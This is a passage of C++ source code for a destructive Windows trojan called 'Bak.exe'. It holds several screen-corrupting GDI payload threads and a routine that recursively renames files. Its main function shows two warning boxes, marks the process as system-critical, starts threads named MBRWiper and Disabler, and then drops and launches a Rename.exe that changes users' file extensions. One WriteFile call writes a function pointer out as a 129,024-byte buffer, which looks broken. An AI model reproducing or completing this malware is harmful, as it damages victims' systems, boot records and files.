        IDC_IBEAM,
        IDC_WAIT,
        IDC_CROSS,
        IDC_UPARROW,
        IDC_SIZEALL,
        IDC_NO,
        IDC_HAND,
        IDC_APPSTARTING,
        IDC_HELP
    };
    int curCount = sizeof(sysCursors) / sizeof(sysCursors[0]);

    while (true) {
        HCURSOR hCur = LoadCursorW(NULL, sysCursors[rand() % curCount]);
        if (hCur) {
            int x = rand() % w;
            int y = rand() % h;
            DrawIcon(hdc, x, y, hCur);
        }
        Sleep(20);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}
DWORD WINAPI Payload8(LPVOID lpParam) {
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);

    BITMAPINFO bmi = { 0 };
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = width;
    bmi.bmiHeader.biHeight = -height;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 24;
    bmi.bmiHeader.biCompression = BI_RGB;

    int stride = ((width * 3 + 3) & ~3);
    int num = stride * height;

    BYTE* array = (BYTE*)VirtualAlloc(NULL, num, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    BYTE* array2 = (BYTE*)VirtualAlloc(NULL, num, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    BYTE* array3 = (BYTE*)VirtualAlloc(NULL, num, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (!array || !array2 || !array3) {
        if (array) VirtualFree(array, 0, MEM_RELEASE);
        if (array2) VirtualFree(array2, 0, MEM_RELEASE);
        if (array3) VirtualFree(array3, 0, MEM_RELEASE);
        return 0;
    }

    double array4[256];
    double num2 = 32.0;
    double num3 = 64.0;
    double num4 = 0.0;

    for (int i = 0; i < 256; i++) {
        double num5 = (double)i;
        if (num5 >= num2 && num5 <= num3) {
            array4[i] = 1.0 / (num3 - num2);
        }
        else {
            array4[i] = 0.0;
        }
        num4 += array4[i];
    }

    for (int j = 0; j < 256; j++) {
        array4[j] /= num4;
        array4[j] *= num;
        array4[j] = floor(array4[j]);
    }

    int num6 = 0;
    for (int k = 0; k < 256; k++) {
        int count = (int)array4[k];
        for (int l = 0; l < count && (l + num6) < num; l++) {
            array3[l + num6] = (BYTE)k;
        }
        num6 += count;
    }

    for (int m = num6; m < num; m++) {
        array3[m] = 0;
    }

    HDC hdc = GetDC(NULL);
    HDC hdcMem = CreateCompatibleDC(hdc);
    HBITMAP hbm = CreateCompatibleBitmap(hdc, width, height);
    HGDIOBJ oldObj = SelectObject(hdcMem, hbm);

    while (true) {
        BitBlt(hdcMem, 0, 0, width, height, hdc, 0, 0, SRCCOPY);
        GetDIBits(hdcMem, hbm, 0, height, array, &bmi, DIB_RGB_COLORS);

        for (int idx = num - 1; idx > 0; idx--) {
            int swapIdx = ((rand() << 15) | rand()) % (idx + 1);
            BYTE tmp = array3[idx];
            array3[idx] = array3[swapIdx];
            array3[swapIdx] = tmp;
        }

        for (int num7 = 0; num7 < num; num7++) {
            array2[num7] = (BYTE)(array[num7] + array3[num7]);
        }

        SetDIBits(hdcMem, hbm, 0, height, array2, &bmi, DIB_RGB_COLORS);
        BitBlt(hdc, 0, 0, width, height, hdcMem, 0, 0, SRCCOPY);

        Sleep(0);
    }

    SelectObject(hdcMem, oldObj);
    DeleteObject(hbm);
    DeleteDC(hdcMem);
    ReleaseDC(NULL, hdc);

    VirtualFree(array, 0, MEM_RELEASE);
    VirtualFree(array2, 0, MEM_RELEASE);
    VirtualFree(array3, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Payload9(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    while (true) {
        int rectW = 10 + (rand() % 400);
        int rectH = 10 + (rand() % 400);
        int x = rand() % w;
        int y = rand() % h;

        HBRUSH hBrush = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        HPEN hPen = CreatePen(PS_SOLID, 1, RGB(rand() % 256, rand() % 256, rand() % 256));

        HGDIOBJ oldBrush = SelectObject(hdc, hBrush);
        HGDIOBJ oldPen = SelectObject(hdc, hPen);

        Rectangle(hdc, x, y, x + rectW, y + rectH);

        SelectObject(hdc, oldBrush);
        SelectObject(hdc, oldPen);
        DeleteObject(hBrush);
        DeleteObject(hPen);

        Sleep(10);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}
DWORD WINAPI Payload10(LPVOID lpParam) {
    double hue = 0.0;

    while (1) {
        HDC hdc = GetDC(HWND_DESKTOP);
        int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);

        BitBlt(hdc, rand() % 5, rand() % 5, rand() % sw, rand() % sh, hdc, rand() % 5, rand() % 5, SRCCOPY);

        BYTE r = (BYTE)(sin(hue) * 127.0 + 128.0);
        BYTE g = (BYTE)(sin(hue + 2.0943951) * 127.0 + 128.0);
        BYTE b = (BYTE)(sin(hue + 4.1887902) * 127.0 + 128.0);

        HBRUSH hBrush = CreateSolidBrush(RGB(r, g, b));
        HGDIOBJ oldBrush = SelectObject(hdc, hBrush);
        PatBlt(hdc, 0, 0, sw, sh, PATINVERT);
        SelectObject(hdc, oldBrush);
        DeleteObject(hBrush);

        hue += 0.05;
        if (hue >= 6.2831853) {
            hue -= 6.2831853;
        }

        ReleaseDC(0, hdc);
    }

    return 0;
}
DWORD WINAPI Payload11(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);
    double hue = 0.0;

    while (true) {
        BYTE r = (BYTE)(sin(hue) * 127.0 + 128.0);
        BYTE g = (BYTE)(sin(hue + 2.0943951) * 127.0 + 128.0);
        BYTE b = (BYTE)(sin(hue + 4.1887902) * 127.0 + 128.0);

        HBRUSH hBgBrush = CreateSolidBrush(RGB(r, g, b));
        HGDIOBJ oldBgBrush = SelectObject(hdc, hBgBrush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        SelectObject(hdc, oldBgBrush);
        DeleteObject(hBgBrush);

        int ellW = 10 + (rand() % 450);
        int ellH = 10 + (rand() % 450);
        int x = rand() % w;
        int y = rand() % h;

        HBRUSH hEllBrush = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        HPEN hPen = CreatePen(PS_SOLID, 1, RGB(rand() % 256, rand() % 256, rand() % 256));

        HGDIOBJ oldBrush = SelectObject(hdc, hEllBrush);
        HGDIOBJ oldPen = SelectObject(hdc, hPen);

        Ellipse(hdc, x, y, x + ellW, y + ellH);

        SelectObject(hdc, oldBrush);
        SelectObject(hdc, oldPen);
        DeleteObject(hEllBrush);
        DeleteObject(hPen);

        hue += 0.05;
        if (hue >= 6.2831853) {
            hue -= 6.2831853;
        }

        Sleep(15);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}
void RefreshScreenClean() {
    RedrawWindow(NULL, NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN);
    InvalidateRect(NULL, NULL, TRUE);
}
#include <filesystem>

namespace fs = std::filesystem;

void Rename(const std::string& folderPath, const std::string& oldExt, const std::string& newExt) {
    std::error_code ec;
    if (!fs::exists(folderPath, ec) || !fs::is_directory(folderPath, ec)) return;

    auto options = fs::directory_options::skip_permission_denied;
    for (const auto& entry : fs::recursive_directory_iterator(folderPath, options, ec)) {
        if (entry.is_regular_file(ec) && entry.path().extension() == oldExt) {
            fs::path newPath = entry.path();
            newPath.replace_extension(newExt);
            fs::rename(entry.path(), newPath, ec);
        }
    }
}
void Start(const std::string& filePath) {
    ShellExecuteA(NULL, "open", filePath.c_str(), NULL, NULL, SW_SHOWNORMAL);
}
void Directory(const std::string& path) {
    std::error_code ec;
    std::filesystem::current_path(path, ec);
}
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    srand((unsigned int)time(NULL));

    if (MessageBoxW(NULL, L"Warning, this is a known trojan as bak.exe. This Trojan will rename all your files to .bak format!", L"Bak.exe", MB_YESNO | MB_ICONWARNING) != IDYES) {
        return 0;
    }

    if (MessageBoxW(NULL, L"Final warning! Are you sure? ", L"Bak.exe", MB_YESNO | MB_ICONWARNING) != IDYES) {
        return 0;
    }
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        BOOLEAN bl; RAPdef rPriv = (RAPdef)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
        RSPICdef fCrit = (RSPICdef)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");
        if (rPriv != NULL && fCrit != NULL) { rPriv(20, TRUE, FALSE, &bl); fCrit(TRUE, NULL, FALSE); }
    }
    CreateThread(0, 0, MBRWiper, 0, 0, 0);
    CreateThread(0, 0, Disabler, 0, 0, 0);
    Sleep(5000);

    HANDLE hSound1 = CreateThread(NULL, 0, Sound1, NULL, 0, NULL);
    HANDLE hPayload1 = CreateThread(NULL, 0, Payload1, NULL, 0, NULL);
    WaitForSingleObject(hSound1, INFINITE);
    TerminateThread(hPayload1, 0);
    CloseHandle(hSound1);
    CloseHandle(hPayload1);
    RefreshScreenClean();

    HANDLE hSound2 = CreateThread(NULL, 0, Sound2, NULL, 0, NULL);
    HANDLE hPayload2 = CreateThread(NULL, 0, Payload2, NULL, 0, NULL);
    WaitForSingleObject(hSound2, INFINITE);
    TerminateThread(hPayload2, 0);
    CloseHandle(hSound2);
    CloseHandle(hPayload2);
    RefreshScreenClean();

    HANDLE hSound3 = CreateThread(NULL, 0, Sound3, NULL, 0, NULL);
    HANDLE hPayload3 = CreateThread(NULL, 0, Payload3, NULL, 0, NULL);
    WaitForSingleObject(hSound3, INFINITE);
    TerminateThread(hPayload3, 0);
    CloseHandle(hSound3);
    CloseHandle(hPayload3);
    RefreshScreenClean();

    HANDLE hSound4 = CreateThread(NULL, 0, Sound4, NULL, 0, NULL);
    HANDLE hPayload4 = CreateThread(NULL, 0, Payload4, NULL, 0, NULL);
    HANDLE hIcons = CreateThread(NULL, 0, icons, NULL, 0, NULL);
    WaitForSingleObject(hSound4, INFINITE);
    TerminateThread(hPayload4, 0);
    TerminateThread(hIcons, 0);
    CloseHandle(hSound4);
    CloseHandle(hPayload4);
    CloseHandle(hIcons);
    RefreshScreenClean();

    HANDLE hSound5 = CreateThread(NULL, 0, Sound5, NULL, 0, NULL);
    HANDLE hPayload5 = CreateThread(NULL, 0, Payload5, NULL, 0, NULL);
    WaitForSingleObject(hSound5, INFINITE);
    TerminateThread(hPayload5, 0);
    CloseHandle(hSound5);
    CloseHandle(hPayload5);
    RefreshScreenClean();

    HANDLE hSound6 = CreateThread(NULL, 0, Sound6, NULL, 0, NULL);
    HANDLE hPayload6 = CreateThread(NULL, 0, Payload6, NULL, 0, NULL);
    HANDLE hInvert = CreateThread(NULL, 0, invert, NULL, 0, NULL);
    HANDLE hTextout = CreateThread(NULL, 0, Textout, NULL, 0, NULL);
    WaitForSingleObject(hSound6, INFINITE);
    TerminateThread(hPayload6, 0);
    TerminateThread(hInvert, 0);
    TerminateThread(hTextout, 0);
    CloseHandle(hSound6);
    CloseHandle(hPayload6);
    CloseHandle(hInvert);
    CloseHandle(hTextout);
    RefreshScreenClean();

    HANDLE hSound7 = CreateThread(NULL, 0, Sound7, NULL, 0, NULL);
    HANDLE hPayload7 = CreateThread(NULL, 0, Payload7, NULL, 0, NULL);
    HANDLE hCur = CreateThread(NULL, 0, cur, NULL, 0, NULL);
    WaitForSingleObject(hSound7, INFINITE);
    TerminateThread(hPayload7, 0);
    TerminateThread(hCur, 0);
    CloseHandle(hSound7);
    CloseHandle(hPayload7);
    CloseHandle(hCur);
    RefreshScreenClean();

    HANDLE hSound8 = CreateThread(NULL, 0, Sound8, NULL, 0, NULL);
    HANDLE hPayload8 = CreateThread(NULL, 0, Payload8, NULL, 0, NULL);
    WaitForSingleObject(hSound8, INFINITE);
    TerminateThread(hPayload8, 0);
    CloseHandle(hSound8);
    CloseHandle(hPayload8);
    RefreshScreenClean();

    HANDLE hSound9 = CreateThread(NULL, 0, Sound9, NULL, 0, NULL);
    HANDLE hPayload9 = CreateThread(NULL, 0, Payload9, NULL, 0, NULL);
    WaitForSingleObject(hSound9, INFINITE);
    TerminateThread(hPayload9, 0);
    CloseHandle(hSound9);
    CloseHandle(hPayload9);
    RefreshScreenClean();

    HANDLE hSound10 = CreateThread(NULL, 0, Sound10, NULL, 0, NULL);
    HANDLE hPayload10 = CreateThread(NULL, 0, Payload10, NULL, 0, NULL);
    WaitForSingleObject(hSound10, INFINITE);
    TerminateThread(hPayload10, 0);
    CloseHandle(hSound10);
    CloseHandle(hPayload10);
    RefreshScreenClean();

    HANDLE hSound11 = CreateThread(NULL, 0, Sound11, NULL, 0, NULL);
    HANDLE hPayload11 = CreateThread(NULL, 0, Payload11, NULL, 0, NULL);
    WaitForSingleObject(hSound11, INFINITE);
    TerminateThread(hPayload11, 0);
    CloseHandle(hSound11);
    CloseHandle(hPayload11);
    RefreshScreenClean();
    DWORD dwBytesWritten;
    HANDLE Renamer = CreateFileW(
        L"C:\\Users\\Rename.exe", GENERIC_ALL,
        FILE_SHARE_READ | FILE_SHARE_WRITE, 0,
        CREATE_ALWAYS, 0, 0);

    WriteFile(Renamer, Rename, 129024, &dwBytesWritten, 0);
    CloseHandle(Renamer);
    Directory("C:\\Users");
    Start("Rename.exe");
    ExitProcess(0);
    return 0;
}
